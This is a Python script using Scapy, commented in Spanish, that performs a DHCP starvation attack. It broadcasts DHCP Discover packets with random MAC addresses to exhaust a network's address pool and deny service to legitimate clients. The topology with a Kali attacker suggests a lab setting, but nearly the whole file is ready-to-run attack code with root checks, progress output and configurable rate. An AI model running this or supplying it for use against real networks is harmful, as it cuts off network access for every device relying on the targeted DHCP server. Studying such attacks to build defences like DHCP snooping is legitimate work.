#!/usr/bin/env python3
"""
DHCP Starvation Attack Script
Agota el pool de direcciones DHCP enviando múltiples solicitudes DHCP Discover
con direcciones MAC aleatorias para causar denegación de servicio (DoS).

Topología:
- Gateway (Router): 192.168.11.1
- Atacante (Kali): 192.168.11.240
- Red Víctimas: 192.168.11.0/24

Uso: sudo python3 starvation.py
"""

from scapy.all import *
import time
import sys

def dhcp_starvation_attack(interface="eth0", num_packets=254, delay=0.05):
    """
    Ejecuta un ataque DHCP Starvation enviando múltiples DHCP Discover
    con direcciones MAC aleatorias para agotar el pool de direcciones IP.
    
    Args:
        interface: Interfaz de red a usar (default: eth0)
        num_packets: Cantidad de paquetes DHCP Discover a enviar (default: 254)
        delay: Retardo entre paquetes en segundos (default: 0.05)
    """
    
    print("[*] Iniciando DHCP Starvation Attack")
    print(f"[*] Interfaz: {interface}")
    print(f"[*] Paquetes a enviar: {num_packets}")
    print(f"[*] Retardo entre paquetes: {delay}s")
    print("[*] Presiona Ctrl+C para detener el ataque\n")
    
    packet_count = 0
    
    try:
        for i in range(num_packets):
            # Generar una dirección MAC aleatoria única para cada solicitud
            # Esto engaña al servidor DHCP pensando que son clientes diferentes
            random_mac = RandString(12, '0123456789abcdef')
            
            # Construir paquete DHCP Discover
            # Ether: Frame Ethernet con broadcast (ff:ff:ff:ff:ff:ff)
            # IP: Origen 0.0.0.0 (cliente sin configuración) a broadcast 255.255.255.255
            # UDP: Puertos DHCP 67 (servidor) y 68 (cliente)
            # BOOTP: Protocolo base DHCP, incluye MAC del cliente
            # DHCP: Opciones de DHCP, aquí solicitamos "discover"
            
            packet = Ether(dst="ff:ff:ff:ff:ff:ff") / \
                     IP(src="0.0.0.0", dst="255.255.255.255") / \
                     UDP(sport=68, dport=67) / \
                     BOOTP(chaddr=random_mac) / \
                     DHCP(options=[("message-type", "discover"), "end"])
            
            # Enviar el paquete por la interfaz de red
            sendp(packet, iface=interface, verbose=False)
            
            packet_count += 1
            
            # Mostrar progreso
            if packet_count % 25 == 0:
                print(f"[+] {packet_count} paquetes DHCP Discover enviados...")
            
            # Esperar el tiempo configurado antes de enviar el siguiente
            time.sleep(delay)
        
        print(f"\n[+] Ataque completado: {packet_count} paquetes enviados")
        print("[*] El pool DHCP debe estar agotado")
        
    except PermissionError:
        print("[-] Error: Se requieren permisos de root (sudo)")
        sys.exit(1)
        
    except KeyboardInterrupt:
        print(f"\n[*] Ataque interrumpido por el usuario")
        print(f"[*] Total de paquetes enviados: {packet_count}")
        sys.exit(0)
        
    except Exception as e:
        print(f"[-] Error durante el ataque: {str(e)}")
        sys.exit(1)


if __name__ == "__main__":
    # Verificar si se ejecuta con permisos de root
    import os
    if os.geteuid() != 0:
        print("[-] Este script requiere permisos de root")
        print("[*] Intenta: sudo python3 starvation.py")
        sys.exit(1)
    
    # Ejecutar el ataque DHCP Starvation
    dhcp_starvation_attack()
